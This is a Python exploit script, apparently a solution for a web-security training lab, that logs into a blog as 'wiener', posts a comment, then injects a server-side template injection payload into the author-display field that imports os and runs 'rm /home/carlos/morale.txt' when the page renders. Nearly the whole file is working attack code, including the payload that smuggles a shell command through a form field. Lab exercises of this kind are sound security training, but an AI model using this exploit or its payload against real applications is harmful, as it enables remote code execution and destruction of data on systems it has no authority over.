import requests
import sys
import urllib3
import time
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}


def get_csrf_token(s, url):
    r = s.get(url, verify=False, proxies=proxies, timeout=10)
    soup = BeautifulSoup(r.text, "html.parser")
    token = soup.find("input", {"name": "csrf"})
    if token:
        return token["value"]
    return None


def login(s, url, username, password):
    login_page = url + "/login"
    csrf = get_csrf_token(s, login_page)
    data = {"username": username, "password": password}
    if csrf:
        data["csrf"] = csrf
    r = s.post(login_page, data=data, verify=False, proxies=proxies, timeout=10)
    if f"Your username is: {username}" in r.text:
        return True
    print(f"[-] Login response snippet: {r.text[:300]}")
    return False


def get_post_path(s, url):
    # find a blog post link on the home page
    r = s.get(url + "/", verify=False, proxies=proxies, timeout=10)
    soup = BeautifulSoup(r.text, "html.parser")

    links = soup.find_all("a")
    for link in links:
        href = link.get("href")
        if href and "/post?postId=" in href:
            return href

    return None


def post_comment_as_wiener(s, url, post_path):
    # post a comment on the given post so wiener's name/nickname gets rendered there
    post_url = url + post_path
    r = s.get(post_url, verify=False, proxies=proxies, timeout=10)
    soup = BeautifulSoup(r.text, "html.parser")

    form = None
    all_forms = soup.find_all("form")
    for f in all_forms:
        action = f.get("action", "")
        if "/comment" in action:
            form = f
            break

    if not form:
        print("[-] Could not find comment form on post page")
        print(f"[-] Page snippet: {r.text[:500]}")
        return None

    data = {}
    inputs = form.find_all("input")
    for inp in inputs:
        name = inp.get("name")
        if name:
            data[name] = inp.get("value", "")

    data["comment"] = "hi"
    data["name"] = "wiener"
    data["email"] = "wiener@example.com"
    data["website"] = ""

    comment_action = form.get("action", "")
    if comment_action.startswith("/"):
        comment_url = url + comment_action
    else:
        comment_url = post_url

    s.post(comment_url, data=data, verify=False, proxies=proxies, timeout=10)
    return post_url


def ssti(s, url):
    payload = "user.nickname}}{% import os %}{{os.system('rm /home/carlos/morale.txt')}}"
    csrf = get_csrf_token(s, url + "/my-account")
    data = {"blog-post-author-display": payload, "csrf": csrf}
    r = s.post(url + "/my-account/change-blog-post-author-display",
               verify=False, proxies=proxies, data=data, timeout=10)
    print("[*] Performing SSTI to delete /home/carlos/morale.txt")
    print(f"[+] Payload is: {payload}")
    print(f"[+] Preference-change response status: {r.status_code}")
    if r.status_code == 200 or r.status_code == 302:
        return True
    return False


def trigger_render(s, url, post_url):
    # this GET is what actually forces the template to render/execute
    print(f"[*] Triggering template render at: {post_url}")
    s.get(post_url, verify=False, proxies=proxies, timeout=10)


def check_solved(s, url, retries=5, delay=1.5):
    for attempt in range(retries):
        r = s.get(url + "/", verify=False, proxies=proxies, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False


def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    if not login(s, url, "wiener", "peter"):
        return False

    post_path = get_post_path(s, url)
    if not post_path:
        print("[-] Could not find a blog post link on the home page")
        return False
    print(f"[+] Using post: {post_path}")

    post_url = post_comment_as_wiener(s, url, post_path)
    if not post_url:
        return False
    print(f"[+] Comment posted as wiener on: {post_url}")

    if not ssti(s, url):
        print("[-] Preference-change request did not return a success status")
        return False

    trigger_render(s, url, post_url)

    return check_solved(s, url)


if __name__ == "__main__":
    sys.exit(0 if main() else 1)